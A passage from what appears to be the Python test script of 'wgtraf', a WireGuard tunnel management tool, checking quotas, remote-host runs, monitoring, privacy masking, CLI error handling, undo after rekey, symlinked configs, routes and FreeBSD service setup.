rc, out, err = rwg("peer", "set", "wgr1", "a", "--over", "suspend")
check("a peer held to a rate whose rule becomes 'suspend' is suspended, not set free",
      (0, True, "quota"), (rc, rconf().peers[0].suspended, rconf().peers[0].cget("Held")))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32", "# Quota = 1G/month\n"), used=2 * 2 ** 30)
sysm.fail = ("tc", "filter")
rc, out, err = rwg("due")
held_then = rconf().peers[0].cget("Held")
sysm.fail = None
rwg("due")
check("over its quota where the kernel will not take the rate: the file does not say it is held, and it is tried again",
      (None, True, "throttle"), (held_then, "it would not" in out + err, rconf().peers[0].cget("Held")))
c = wt.Conf.parse(BASE + rpeer(1, "a", "10.50.0.2/32", "# Quota = 1G/month\n# Held = quota\n# Expires = %s\n"
                                % wt.iso(time.time() - 86400)))
c.peers[0].suspended = True
fresh(c.text(), used=0)
rc, out, err = rwg("due")
rc2, out2, err2 = rwg("due")
check("within its quota again but expired meanwhile: it stays suspended, and that is said once, not every minute",
      (True, None, True, False),
      (rconf().peers[0].suspended, rconf().peers[0].cget("Held"), "stays suspended" in out, "a" in (out2 + err2).split()))
c = wt.Conf.parse(BASE + rpeer(1, "a", "10.50.0.2/32", "# Quota = 1G/month\n# Held = quota\n"))
c.peers[0].suspended = True
fresh(c.text(), used=2 * 2 ** 30)
rc, out, err = rwg("suspend", "wgr1", "a")
check("a peer suspended for its quota and then suspended by hand is the operator's to resume",
      (0, None, True, True), (rc, rconf().peers[0].cget("Held"), rconf().peers[0].suspended, "until resumed" in out))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32", "# Quota = 1G/month\n"), used=5)
real_released, wt.RELEASED, said = wt.RELEASED, "2999-01-01", []
wt.emit = said.append
n = wt.account(R)
wt.emit, wt.RELEASED = REAL_EMIT, real_released
check("a clock from before wgtraf existed: nothing is counted by it, so no period begins again",
      (0, True, 5), (n, "cannot be right" in said[0], json.loads(read(RUSE))["wgr1/" + RP[1]]["used"]))

# -- other hosts
seen = []
real_bounded = wt.run_bounded
wt.run_bounded = lambda argv, **kw: (seen.append(argv), (0, b"ok\n", b""))[1]


class Here:
    host, ssh, remote_wgtraf, dir, interval = None, None, None, R, 1.0


src = wt.Sources(Here, wt.ConfCache(R))
wt.DRY = True
src.run("osaka", ["suspend", "wg0", "alice"])
wt.DRY = False
src.run("osaka", ["suspend", "wg0", "alice"])
wt.run_bounded = real_bounded
check("a dry run here is a dry run on the other host, and a dead connection there is noticed",
      (True, False, True), (seen[0][-1].endswith(" --dry-run"), seen[1][-1].endswith("--dry-run"),
                            "ServerAliveInterval=15" in " ".join(seen[0])))
Here.ssh = "ssh -o 'unfinished"
check("--ssh: a command that cannot be read is refused in words", True, refused(wt.Sources, Here, wt.ConfCache(R)))
if os.name == "posix":
    holder = subprocess.Popen([sys.executable, "-c", "import fcntl, sys, time; f = open(sys.argv[1], 'w'); "
                               "fcntl.flock(f, fcntl.LOCK_EX); print('held', flush=True); time.sleep(30)",
                               os.path.join(R, ".wgtraf.lock")], stdout=subprocess.PIPE)
    holder.stdout.readline()
    try:
        with wt.Lock(R, wait=False):
            got = "taken"
    except wt.Busy:
        got = "busy"
    holder.kill()
    holder.wait()
    holder.stdout.close()
    with wt.Lock(R, wait=False):
        after = "taken"
    check("the lock: one who is not to wait is told that another wgtraf is at work", ("busy", "taken"), (got, after))
    t = time.time()
    slow = wt.run_bounded(["sh", "-c", "sleep 30"], timeout=0.6)
    flood = wt.run_bounded(["sh", "-c", "dd if=/dev/zero bs=1000 count=3000 2>/dev/null; sleep 30"], limit=1000, timeout=20)
    fed = wt.run_bounded(["cat"], feed=b"a secret\n")
    gone = wt.run_bounded(["true"], feed=b"x" * 200000)
    check("a command on another host is given so long and may say so much, and no more; a line for its "
          "standard input reaches it",
          ((None, b""), (None, 1000), (0, b"a secret\n"), 0, True),
          (slow[:2], (flood[0], len(flood[1])), fed[:2], gone[0], time.time() - t < 15))
    feed = wt.HostFeed("h", ["sh", "-c", "sleep 20", "ssh"], "wgtraf", 1.0)
    feed.poll(time.time() + 12)
    quiet, alive = feed.error, feed.proc is not None
    feed.poll(time.time() + 40)
    check("a host that is connected and says nothing is not waited for for ever: the connection is made anew",
          (True, True, True, True), (quiet == "connecting", alive, feed.proc is None,
                                     "connecting again" in feed.error))
    feed.close()


# -- the monitor
def sample(rows, port=51900):
    """A tunnel as parse_dump gives it. rows: (key, endpoint, handshake, rx, tx)."""
    text = "\t".join(["wg0", "x", RP[0], str(port), "off"]) + "\n" + "".join(
        "\t".join(["wg0", k, "(none)", ep, "10.50.0.2/32", str(hs), str(rx), str(tx), "off"]) + "\n"
        for k, ep, hs, rx, tx in rows)
    return wt.parse_dump(text)["wg0"]


m = wt.Monitor()
m.update({}, {}, T0, times={})
m.update({"osaka:wg0": sample([(RP[1], "198.51.100.7:1", T0, 0, 0)])}, {}, T0 + 1, times={"osaka:wg0": T0 + 1})
first_news = [e[3] for e in m.take()]
m.update({"osaka:wg0": sample([(RP[1], "198.51.100.7:1", T0, 0, 0)]), "osaka:wg1": sample([])}, {}, T0 + 2,
         times={"osaka:wg0": T0 + 2, "osaka:wg1": T0 + 2})
check("another host's first sample is where things stand, not news; a tunnel that appears there later is",
      ([], [("osaka:wg1", "tun-up")]), (first_news, [(e[1], e[3]) for e in m.take()]))
m.stale_after = 20
m.update({"osaka:wg0": sample([(RP[1], "198.51.100.7:1", T0, 5000, 0)])}, {}, T0 + 3, times={"osaka:wg0": T0 + 3})
old = {"osaka:wg0": sample([(RP[1], "198.51.100.7:1", T0, 5000, 0)])}
m.take()
m.update(old, {}, T0 + 8, times={"osaka:wg0": T0 + 3})
soon = [e[3] for e in m.take()]
m.update(old, {}, T0 + 40, times={"osaka:wg0": T0 + 3})
t = m.tunnels["osaka:wg0"]
late = [(e[3], "nothing heard from osaka" in e[4]) for e in m.take()]
in_metrics = 'tunnel="osaka:wg0"' in wt.metrics_text(m, T0 + 40)
m.update(old, {}, T0 + 60, times={"osaka:wg0": T0 + 3})
again = m.take()
m.update(old, {}, T0 + 61, times={"osaka:wg0": T0 + 61})
check("a host that has gone silent: said once, its tunnels marked and their rates no rates, and left out of the "
      "metrics; and said again when it is back",
      ([], [("tun-dn", True)], "no news", 0.0, False, [], [("tun-up", True)], "up"),
      (soon, late, "no news" if t.stale or True else "", t.peers[RP[1]].rx_rate, in_metrics, again,
       [(e[3], "heard from again" in e[4]) for e in m.take()], t.state))
m = wt.Monitor()
m.update({"wg0": sample([(RP[1], "198.51.100.7:1", T0 - 10, 0, 0)])}, {}, T0)
m.update({"wg0": sample([(RP[1], "198.51.100.7:1", 0, 0, 0)])}, {}, T0 + 1)
check("a tunnel started again between two looks: its peers are down, with the reason, not an event nobody knows",
      [("down", True)], [(e[3], "reset" in e[4]) for e in m.take()])
m = wt.Monitor()
m.update({"wg0": sample([(RP[1], "198.51.100.7:1", T0 - 10, 0, 0)])}, {}, T0)
m.update({"wg0": sample([(RP[1], "198.51.100.7:1", T0 + 20, 0, 0)])}, {}, T0 + 600)
check("after a gap in the samples a peer that had a new handshake and went away again is gone, not rekeyed",
      ["idle"], [e[3] for e in m.take()])
m, rates = wt.Monitor(), []
for at, rx in ((T0, 0), (T0 + 1, 1000), (T0 + 1.01, 1010), (T0 + 2, 3000)):
    m.update({"wg0": sample([(RP[1], "198.51.100.7:1", T0, rx, 0)])}, {}, at)
    rates.append(m.tunnels["wg0"].peers[RP[1]].rx_rate)
check("two looks a hundredth of a second apart do not make the rate nothing: the last one stands, and the next "
      "is measured over the whole second", [0.0, 1000.0, 1000.0, 2000.0], rates)
big = wt.parse_dump("wg0\tx\t%s\t1\toff\nwg0\t%s\t(none)\t%s\t%s\t1\t2\t3\toff\n" % (RP[0], RP[1], "9" * 10 ** 6, "1" * 10 ** 5))
m.event(T0, "wg0", "", "roam", "x" * 5000)
check("what another host sends is held to a size: an endpoint, the networks, what an event says",
      (True, True, 300), (len(big["wg0"]["peers"][0]["endpoint"]) <= 300, len(big["wg0"]["peers"][0]["allowed"]) <= 16000,
                          len(m.events[-1][4])))
wt.SHOW["private"] = True
line = wt.event_text((T0, "wg0", E[:10], "roam", "198.51.100.7:1 -> [fe80::1%eth0]:2", E))
m = wt.Monitor()
m.update({"wg0": sample([(RP[1], "198.51.100.7:1", T0, 0, 0)])}, {}, T0)
hidden_match = len(m.peers("name", "198.51"))
wt.SHOW["private"] = False
check("privacy: an event printed without the display hides the same things; a scoped address is hidden whole; "
      "the filter does not match what is hidden",
      (False, False, True, 0, 1), ("198.51" in line, "fe80" in line or "eth0" in line, "(unnamed)" in line, hidden_match,
                                  len(m.peers("name", "198.51"))))
sysm.dump = F[2]
rc, out, err = wg("top", "--dir", M, "--seconds", "0", "--json", "--private")
rc2, out2, err2 = wg("monitor", "--dump", "--private", "--replay", REPLAY, "--dir", M)
sysm.dump = ""
check("privacy: top --json and monitor --dump take --private too", (0, False, 0, False, True),
      (rc, PA in out, rc2, "198.51.100" in out2 or "203.0.113" in out2, "(hidden)" in out2))
m = wt.Monitor()
t = m.tunnels["wg0"] = wt.TunnelStat("wg0")
for k in ("AAAAAAAAAA" + "B" * 33 + "=", "AAAAAAAAAA" + "C" * 33 + "=", "AAAAAAAAAA" + "D" * 33 + "="):
    t.peers[k] = wt.PeerStat("wg0", k)
series = [x.split(" ")[0] for x in wt.metrics_text(m, T0).split("\n") if x.startswith("wgtraf_peer_up{")]
mt = wt.Metrics(interval=10.0)
mt.tick(m, T0)
body = mt.body
m.counts["up"] += 1
mt.tick(m, T0 - 3600)
check("metrics: no two series alike whatever the keys are, and a clock set back does not stop them",
      (3, 3, True), (len(series), len(set(series)), mt.body != body))
wt.shutil.which = lambda name: None
no_hook = refused(wt.Notifier, "/no/such/hook")
wt.shutil.which = lambda name: "/usr/bin/" + name
n = wt.Notifier("hook")
n.failed += 2
check("--on-event: a command that is not there is refused at the start; one that fails later is said, once",
      (True, 1, []), (no_hook, len(n.complaints()), n.complaints()))

# -- the commands
fresh(BASE + rpeer(1, "a", "10.50.0.2/32"))
write(os.path.join(TMP, "exists.conf"), "x")
rc, out, err = rwg("peer", "add", "wgr1", "zed", "-o", os.path.join(TMP, "exists.conf"))
rc2, out2, err2 = rwg("peer", "add", "wgr1", "zed", "--client-allowed-ips", "nowhere")
rc3, out3, err3 = rwg("peer", "rekey", "wgr1", "a", "-o", os.path.join(TMP, "exists.conf"))
check("peer add, peer rekey: what would stop the new configuration being handed over is found before anything "
      "is changed, so no key is made and lost",
      (1, True, 1, 1, "x", False, RP[1]),
      (rc, "there already" in err, rc2, rc3, read(os.path.join(TMP, "exists.conf")), "zed" in read(RCONF),
       rconf().peers[0].get("PublicKey")))
fresh((BASE + rpeer(1, "a", "10.50.0.2/32")).replace("# Endpoint = vpn.example.com", "# Endpoint = see the wiki"))
rc, out, err = rwg("peer", "add", "wgr1", "zed")
check("peer add: a note in the file of where peers reach this side that is no host is refused, not tripped over",
      (1, True, False), (rc, "is not HOST" in err, "zed" in read(RCONF)))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32"))
sysm.fail = ("wg", "syncconf")
rc, out, err = rwg("peer", "add", "wgr1", "zed")
sysm.fail = None
check("peer add: if the running tunnel will not take the peer, its configuration is handed over all the same",
      (1, True, True, True), (rc, "PrivateKey = " in out, "did not take the change" in err, "zed" in read(RCONF)))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32"))
rwg("peer", "add", "wgr1", "branch", "--allowed-ips", "192.168.50.0/24")
rwg("peer", "add", "wgr1", "next")
check("peer add --allowed-ips: the address the peer is given is one it may send from, and is not given out again",
      (["192.168.50.0/24", "10.50.0.3/32"], ["10.50.0.4/32"]),
      (rconf().find_peer("branch").values("AllowedIPs"), rconf().find_peer("next").values("AllowedIPs")))
rc, out, err = rwg("peer", "add", "wgr1", "self", "--ip", "10.50.0.1")
check("peer add --ip: not the tunnel's own address", (1, True), (rc, "own address" in err))
fresh(BASE + "\n[Peer]\nPublicKey = %s\nAllowedIPs = 10.50.0.2/32\n" % RP[1])
before = read(RCONF)
rc, out, err = rwg("peer", "remove", "wgr1", "")
rc2, out2, err2 = rwg("suspend", "wgr1", " ")
check("an empty name is nobody: not the peer that has none", (1, True, 1, True),
      (rc, "say which peer" in err, rc2, read(RCONF) == before))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32", "# Quota = 1G/month\n"), used=int(0.85 * 2 ** 30))
rc, out, err = rwg("usage", "--json")
check("usage --json: what is said on the way goes to stderr, and stdout is JSON alone",
      (0, "a", True), (rc, json.loads(out)[0]["peer"], "of its quota" in err and "has used 8" in err))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32"))
rc, out, err = rwg("peer", "set", "wgr1", "a", "--new-psk", "--no-psk")
real_which = wt.shutil.which
wt.shutil.which = lambda name: None if name == "tc" else "/usr/bin/" + name
rc2, out2, err2 = rwg("peer", "set", "wgr1", "a", "--limit", "5M")
rc3, out3, err3 = rwg("peer", "add", "wgr1", "q", "--quota", "5G")
rc4, out4, err4 = rwg("peer", "add", "wgr1", "q", "--quota", "5G", "--over", "suspend")
wt.shutil.which = real_which
check("peer set: --new-psk with --no-psk is refused; a rate without tc installed is refused before anything is written",
      (1, True, 1, True, False, 1, 0), (rc, "not both" in err, rc2, "tc program" in err2, "Limit" in read(RCONF), rc3, rc4))
rc, out, err = rwg("set", "wgr1", "--mtu", "1380", "--nat", "off")
check("set: --nat off beside another change does not lose the word that a restart is needed", (0, True),
      (rc, "restart" in out.lower()))
rc = rwg("stale", "--s")[0]
rc2 = rwg("remove", "wgr1", "--p")[0]
check("options are not guessed from their first letters", (2, 2, True), (rc, rc2, os.path.exists(RCONF)))
sysm.dump = ""
rc = wg("top", "-c", "0", "--dir", M, "--seconds", "0")[0]
rc2 = wg("feed", "--interval", "0", "--dir", M)[0]
kept, os.environ["WGTRAF_DIR"] = os.environ["WGTRAF_DIR"], ""
default_dir = wt.build_parser().parse_args(["list"]).dir
os.environ["WGTRAF_DIR"] = kept
check("top -c 0 and feed --interval 0 are refused; an empty WGTRAF_DIR is no directory at all",
      (1, 1, wt.DEFAULT_DIR), (rc, rc2, default_dir))
fresh((BASE + rpeer(1, "a", "junk, 10.50.0.2/32")).replace("# Endpoint = vpn.example.com", "# Endpoint = see the wiki"))
real_ping, wt.ping = wt.ping, lambda host, *a, **kw: None     # nobody is really pinged from here
rc, out, err = rwg("doctor", "wgr1", "a")
rc2, out2, err2 = rwg("doctor", "wgr1")
wt.ping = real_ping
check("doctor judges a file with nonsense in it; it does not fall over it",
      (True, True, False), (rc in (0, 1), rc2 in (0, 1), "went wrong inside" in err + err2))
real_due = wt.cmd_due
wt.cmd_due = lambda a: 1 // 0
rc, out, err = wg("due")


def piped(a):
    raise BrokenPipeError


wt.cmd_due = piped
rc2, out2, err2 = wg("due")
wt.cmd_due = real_due
check("a fault inside wgtraf is one line and exit status 2, not a traceback; a reader that has enough is no error",
      (2, True, False, 0, ""), (rc, "went wrong inside wgtraf (ZeroDivisionError" in err, "Traceback" in err, rc2, err2))


class Interrupted(TwoEnds):
    def run(self, host, argv, feed=None):
        if host == "root@toronto.example.net" and argv[0] == "add":
            raise KeyboardInterrupt
        return TwoEnds.run(self, host, argv, feed)


class Mute(TwoEnds):
    def run(self, host, argv, feed=None):
        ok, said = TwoEnds.run(self, host, argv, feed)
        return ok, [x.replace("listening on UDP port 5", "listening on UDP port none: 5") if 0 else
                    ("listening on UDP port " if x.startswith("listening on UDP port ") else x) for x in said]


real_link, wt.link_runner = wt.link_runner, lambda a: Interrupted()
rc = wg("link", "osaka", "root@toronto.example.net", "--network", "10.94.0.0/30", "--name", "wgl7")[0]
wt.link_runner = lambda a: Mute()
rc2, out2, err2 = wg("link", "osaka", "root@toronto.example.net", "--network", "10.94.0.0/30", "--name", "wgl8")
wt.link_runner = real_link
check("link: Ctrl-C half way leaves nothing half made; an end that does not say its port is an error in words",
      (130, False, 1, True, False), (rc, "wgl7" in wt.conf_names(ENDS["osaka"]), rc2, "did not say" in err2,
                                     "wgl8" in wt.conf_names(ENDS["osaka"])))
sysm.up.discard("wgr1")
sysm.running, sysm.fail, sysm.dump = {}, None, ""

# ------------------------- a key that comes back, a file that is a link

fresh(BASE + rpeer(1, "a", "10.50.0.2/32") + rpeer(2, "b", "10.50.0.3/32"), used=700)
wt.account(R)                       # the counters are known from here on
sysm.dump = sysm.dump.replace("\t0\t0\toff", "\t1000\t500\toff")
rc, out, err = rwg("peer", "rekey", "wgr1", "a")
new_key = rconf().find_peer("a").get("PublicKey")
mid = wt.load_usage(R)
rc2, out2, err2 = rwg("undo", "wgr1")
back = wt.load_usage(R)
rc3, out3, err3 = rwg("undo", "wgr1")
again = wt.load_usage(R)
check("peer rekey: what passed under the old key since the last count is counted before the key goes",
      (0, 2200, False), (rc, mid.get("wgr1/" + new_key, {}).get("used"), "wgr1/" + RP[1] in mid))
check("undo after peer rekey: what the peer has used goes back with it to its earlier key, and forward again "
      "when the change is put back",
      (0, 0, RP[1], 2200, False, 2200, False),
      (rc2, rc3, wt.Conf.parse(read(RCONF + ".bak")).find_peer("a").get("PublicKey"),
       back.get("wgr1/" + RP[1], {}).get("used"), "wgr1/" + new_key in back,
       again.get("wgr1/" + new_key, {}).get("used"), "wgr1/" + RP[1] in again))
check("undo after peer rekey: the counters seen under the other key are not carried along",
      (False, False), ("rx" in back.get("wgr1/" + RP[1], {}), "rx" in again.get("wgr1/" + new_key, {})))
one = wt.Conf.parse(BASE + rpeer(1, "a", "10.50.0.2/32") + rpeer(2, "b", "10.50.0.3/32"))
check("a peer is the same peer under another key only where nothing else about it differs, and only one answers",
      ({RP[1]: RP[3]}, {}, {}, {}, {}),
      (wt.rekeyed(one, wt.Conf.parse(BASE + rpeer(3, "a", "10.50.0.2/32") + rpeer(2, "b", "10.50.0.3/32"))),
       wt.rekeyed(one, wt.Conf.parse(BASE + rpeer(3, "c", "10.50.0.2/32") + rpeer(2, "b", "10.50.0.3/32"))),
       wt.rekeyed(one, wt.Conf.parse(BASE + rpeer(3, "a", "10.50.0.9/32") + rpeer(2, "b", "10.50.0.3/32"))),
       wt.rekeyed(one, wt.Conf.parse(BASE + rpeer(3, "a", "10.50.0.2/32") + rpeer(4, "a", "10.50.0.2/32")
                                     + rpeer(2, "b", "10.50.0.3/32"))),
       wt.rekeyed(one, one)))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32"), used=700)
rwg("peer", "remove", "wgr1", "a")
rwg("undo", "wgr1")
check("undo of anything else leaves the counts alone", 700, wt.load_usage(R).get("wgr1/" + RP[1], {}).get("used"))

fresh(BASE + rpeer(1, "a", "10.50.0.2/32"))
FAR = os.path.join(TMP, "elsewhere.conf")
os.replace(RCONF, FAR)
try:
    os.symlink(FAR, RCONF)
    can_link = True
except (OSError, NotImplementedError, AttributeError):
    can_link = False
    os.replace(FAR, RCONF)
if can_link:
    rc, out, err = rwg("list")
    check("a tunnel's file that is a symbolic link: a command a person runs says so, beside what it prints",
          (0, True, True, False),
          (rc, err.startswith("wgtraf: warning: wgr1.conf is a symbolic link to "), "elsewhere.conf" in err,
           "symbolic" in out))
    rc, out, err = rwg("check")
    check("check: a file that is a symbolic link is a warning there too", True,
          "wgr1: warning: the file is a symbolic link to " in out)
    rc, out, err = rwg("peer", "list", "wgr0")
    check("a link is only spoken of by a command that is about that tunnel, or about all of them", False,
          "symbolic" in err)
    rc, out, err = rwg("due")
    rc2, out2, err2 = rwg("monitor", "--dump", "--replay", REPLAY)
    check("what runs every minute for a service does not say it every minute; the display's text form does",
          ("", True), (err, "symbolic link" in err2))
    before = read(FAR)
    rc, out, err = rwg("peer", "set", "wgr1", "a", "--keepalive", "25")
    check("the change that puts a file in the link's place says that it did; what the link pointed to is as it was",
          (0, True, False, before, True),
          (rc, "was a symbolic link to " in out, os.path.islink(RCONF), read(FAR),
           "PersistentKeepalive = 25" in read(RCONF)))
    rc, out, err = rwg("list")
    check("once the file is a file there is no more to say", "", err)
    os.unlink(RCONF)
    write(os.path.join(R, "wgr2.conf"), BASE)
    os.symlink(FAR, RCONF)
    os.symlink(FAR, os.path.join(R, "wgr3.conf"))
    check("several links are one line", (True, None),
          ("wgr1.conf, wgr3.conf are symbolic links" in wt.link_warning(R), wt.link_warning(R, "wgr2")))
else:
    print("skip  a tunnel's file that is a symbolic link: this system makes none for this user")

fresh(BASE)
kept_list = wt.cmd_list


def denied(a):
    raise PermissionError(13, "Permission denied", "/etc/wireguard/wg0.conf")


wt.cmd_list = denied
rc, out, err = rwg("list")
wt.cmd_list = kept_list
check("a file that may not be read is one line, not a page of traceback", (1, True),
      (rc, err.startswith("wgtraf: Permission denied: /etc/wireguard/wg0.conf")))
fresh(BASE)
sysm.up.discard("wgr1")
sysm.running, sysm.fail, sysm.dump = {}, None, ""

# ------------------- what 0.17.3 put right: keys, routes, copies, owners

PSK = wt.gen_psk()
fresh(BASE + rpeer(1, "a", "10.50.0.2/32", "PresharedKey = %s\n" % PSK) + rpeer(2, "b", "10.50.0.3/32"))
sysm.running[("wgr1", "preshared-keys")] = "%s\t%s\n%s\t(none)" % (RP[1], PSK, RP[2])
rc, out, err = rwg("peer", "set", "wgr1", "a", "--no-psk")
calls = sysm.take()
check("peer set --no-psk: the running peer's preshared key is taken away by name, since wg syncconf leaves it; "
      "a peer that has none is not touched",
      (0, True, False, False),
      (rc, "wg set wgr1 peer %s preshared-key %s" % (RP[1], os.devnull) in calls,
       any(c.startswith("wg set wgr1 peer %s" % RP[2]) for c in calls), "PresharedKey" in read(RCONF)))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32", "PresharedKey = %s\n" % PSK))
sysm.running[("wgr1", "preshared-keys")] = "%s\t%s" % (RP[1], PSK)
rwg("peer", "set", "wgr1", "a", "--keepalive", "25")
check("a peer whose file gives it a preshared key keeps it", False,
      any("preshared-key" in c for c in sysm.take()))

fresh(BASE + rpeer(1, "a", "10.50.0.2/32"))
sysm.routes = {"192.168.60.0/24": "192.168.60.0/24 dev eth0 proto kernel scope link src 192.168.60.5 \n",
               "192.168.61.0/24": "192.168.61.0/24 dev eth0 proto dhcp scope link src 192.168.61.5 metric 100 \n",
               "192.168.62.0/24": "192.168.62.0/24 dev wgr1 scope link \n"}
rc, out, err = rwg("peer", "set", "wgr1", "a", "--allowed-ips", "10.50.0.2/32,192.168.60.0/24,192.168.61.0/24,192.168.62.0/24")
calls = sysm.take()
check("a route another device already has is left to it, and said; one at another metric, or the tunnel's own, "
      "is no hindrance",
      (0, False, True, True, True),
      (rc, any("192.168.60.0/24" in c for c in calls), "ip -4 route replace 192.168.61.0/24 dev wgr1" in calls,
       "ip -4 route replace 192.168.62.0/24 dev wgr1" in calls,
       "192.168.60.0/24 already has a route by eth0" in out and "192.168.61" not in out))
fresh(BASE + rpeer(1, "a", "10.50.0.2/32,192.168.60.0/24") + rpeer(2, "b", "10.50.0.3/32,192.168.61.0/24"))
sysm.routes = {"192.168.60.0/24": "192.168.60.0/24 dev eth0 proto kernel scope link src 192.168.60.5 \n",
               "192.168.61.0/24": "192.168.61.0/24 dev eth0 proto dhcp scope link src 192.168.61.5 metric 100 \n"}
rc, out, err = rwg("check")
rc2, out2, err2 = rwg("doctor", "wgr1")
check("check: a peer's network that another device already has a route to is a warning that says the tunnel "
      "will not start; one at another metric is not; doctor says the same",
      (0, True, True, False, True),
      (rc, "wgr1: warning: 192.168.60.0/24, an AllowedIP of a, already has a route by eth0" in out,
       "wg-quick will not bring wgr1 up" in out, "192.168.61.0/24" in out,
       "file: 192.168.60.0/24, an AllowedIP of a, already has a route by eth0" in out2))
fresh(BASE + "Table = off\n" + rpeer(1, "a", "10.50.0.2/32,192.168.60.0/24"))
sysm.routes = {"192.168.60.0/24": "192.168.60.0/24 dev eth0 proto kernel scope link src 192.168.60.5 \n"}
rc, out, err = rwg("check")
fresh(BASE + rpeer(1, "a", "10.50.0.2/32,192.168.60.0/24"))
sysm.routes = {"192.168.60.0/24": "192.168.60.0/24 dev eth0 proto kernel scope link src 192.168.60.5 \n"}
rwg("suspend", "wgr1", "a")
rc2, out2, err2 = rwg("check")
check("check: where wg-quick adds no routes (Table = off), or the peer is suspended, there is nothing to warn of",
      (False, False), ("already has a route" in out, "already has a route" in out2))
sysm.routes = {"fd00:60::/64": "fd00:60::/64 dev eth0 proto kernel metric 256 pref medium\n",
               "fd00:61::/64": "fd00:61::/64 dev eth0 metric 1024 pref medium\n"}
check("the same for IPv6, where a route with no metric given has 1024", (None, "eth0"),
      (wt.route_owner(ipaddress.ip_network("fd00:60::/64"), "wgr1"),
       wt.route_owner(ipaddress.ip_network("fd00:61::/64"), "wgr1")))
sysm.routes = {}

crlf = (BASE + rpeer(1, "a", "10.50.0.2/32")).replace("\n", "\r\n").encode()
fresh(BASE)
with open(RCONF, "wb") as f:
    f.write(crlf)
rc, out, err = rwg("peer", "set", "wgr1", "a", "--keepalive", "25")
with open(RCONF + ".bak", "rb") as f:
    kept_copy = f.read()
rc2, out2, err2 = rwg("undo", "wgr1")
with open(RCONF, "rb") as f:
    put_back = f.read()
check("the copy kept for undo is the file byte for byte, line ends and all, and undo puts back just that",
      (0, 0, crlf, crlf), (rc, rc2, kept_copy, put_back))

if os.name == "posix" and os.geteuid() == 0:
    kept_xdg = os.environ.get("XDG_CONFIG_HOME")
    home = os.path.join(TMP, "somebody")
    os.mkdir(home)
    os.chown(home, 65534, 65534)
    os.environ["XDG_CONFIG_HOME"] = os.path.join(home, ".config")
    wt.save_options({"theme": "dark"})
    owners = [os.stat(os.path.join(home, *x)).st_uid for x in ((".config",), (".config", "wgtraf"),
                                                              (".config", "wgtraf", "options.json"))]
    wt.save_options({"theme": "light"})
    owners.append(os.stat(os.path.join(home, ".config", "wgtraf", "options.json")).st_uid)
    os.environ["XDG_CONFIG_HOME"] = os.path.join(TMP, "roots", ".config")
    os.mkdir(os.path.join(TMP, "roots"))
    wt.save_options({"theme": "dark"})
    owners.append(os.stat(os.path.join(TMP, "roots", ".config", "wgtraf", "options.json")).st_uid)
    os.symlink("/etc", os.path.join(TMP, "decoy"))
    wt.hand_over_dir(os.path.join(TMP, "decoy"), (65534, 65534))
    owners.append(os.stat("/etc").st_uid)
    if kept_xdg is None:
        del os.environ["XDG_CONFIG_HOME"]
    else:
        os.environ["XDG_CONFIG_HOME"] = kept_xdg
    check("options saved by root into somebody's home (sudo that keeps HOME) are that somebody's, with the "
          "directories made for them; in root's own home they are root's; a link is never followed",
          [65534, 65534, 65534, 65534, 0, 0], owners)
else:
    print("skip  who the saved options belong to: needs root on a Unix")
fresh(BASE)
sysm.up.discard("wgr1")
sysm.running, sysm.fail, sysm.dump = {}, None, ""

# ------------------------------------------------------------- FreeBSD

FB = os.path.join(TMP, "freebsd")
os.mkdir(FB)
linux_os, linux_dir = wt.OS, wt.DEFAULT_DIR
wt.OS = wt.FreeBSD()
wt.DEFAULT_DIR = FB              # the directory rc.conf's service reads: pretend the test directory is it
linux_state = (set(sysm.up), dict(sysm.running), sysm.fail, sysm.dump, dict(sysm.routes))
sysm.up, sysm.running, sysm.fail, sysm.dump, sysm.routes, sysm.rc = set(), {}, None, "", {}, {}
sysm.take()


def fwg(*argv):
    return wg(*(argv + ("--dir", FB)))


def fconf(name="wg0"):
    return wt.Conf.parse(read(os.path.join(FB, name + ".conf")))


check("FreeBSD: the files are where its wireguard-tools keeps them, and it says what it does not do yet",
      ("/usr/local/etc/wireguard", False, False, "FreeBSD"),
      (wt.FreeBSD.conf_dir, wt.OS.can_shape, wt.OS.can_nat, wt.OS.name))
rc, out, err = fwg("add", "wg0", "--address", "10.60.0.1/24", "--endpoint", "vpn.example.com", "--boot", "--up")
check("FreeBSD, add --boot --up: the tunnel is named in rc.conf and the service switched on; it is brought "
      "up by wg-quick, and nothing is asked of systemd",
      (0, "wg0", "YES", ["sysrc wireguard_interfaces=wg0", "sysrc wireguard_enable=YES", "wg-quick up wg0"]),
      (rc, sysm.rc.get("wireguard_interfaces"), sysm.rc.get("wireguard_enable"), sysm.take()))
fwg("add", "wg1", "--address", "10.61.0.1/24", "--boot")
rc, out, err = fwg("list")
check("FreeBSD: a second tunnel is added to the list in rc.conf, not put in place of the first; list shows both "
      "as starting at boot",
      ("wg0 wg1", 2), (sysm.rc.get("wireguard_interfaces"), len([x for x in out.split("\n") if " yes " in x])))
sysm.take()
rc, out, err = fwg("disable", "wg1")
check("FreeBSD, disable: that tunnel alone leaves the list", (0, "wg0", ["sysrc wireguard_interfaces=wg0"]),
      (rc, sysm.rc.get("wireguard_interfaces"), sysm.take()))
sysm.rc["wireguard_enable"] = "NO"
rc, out, err = fwg("list")
check("FreeBSD: a tunnel in the list does not start at boot while the service is switched off", 0,
      len([x for x in out.split("\n") if " yes " in x]))
sysm.rc["wireguard_enable"] = "YES"
rc, out, err = fwg("suspend", "wg0")
check("FreeBSD, suspend TUNNEL: down by wg-quick, and out of rc.conf's list",
      (0, "boot", ["wg-quick down wg0", "sysrc wireguard_interfaces="]),
      (rc, fconf().interface.cget("Suspended"), sysm.take()))
rc, out, err = fwg("resume", "wg0")
check("FreeBSD, resume TUNNEL: in the list again, and up",
      ["sysrc wireguard_interfaces=wg0", "sysrc wireguard_enable=YES", "wg-quick up wg0"], sysm.take())
rc, out, err = wg("enable", "wg0", "--dir", os.path.join(TMP, "elsewhere"))
rc2, out2, err2 = wg("add", "wgz", "--address", "10.62.0.1/24", "--boot", "--dir", os.path.join(TMP, "elsewhere"))
check("FreeBSD: starting at boot is only for the directory the service reads, and it is named for what it is",
      (1, True, False, 1, True),
      (rc, "the wireguard service of rc.conf" in err or "no tunnel" in err, "systemd" in err + err2, rc2,
       "the wireguard service of rc.conf" in err2))

# routes
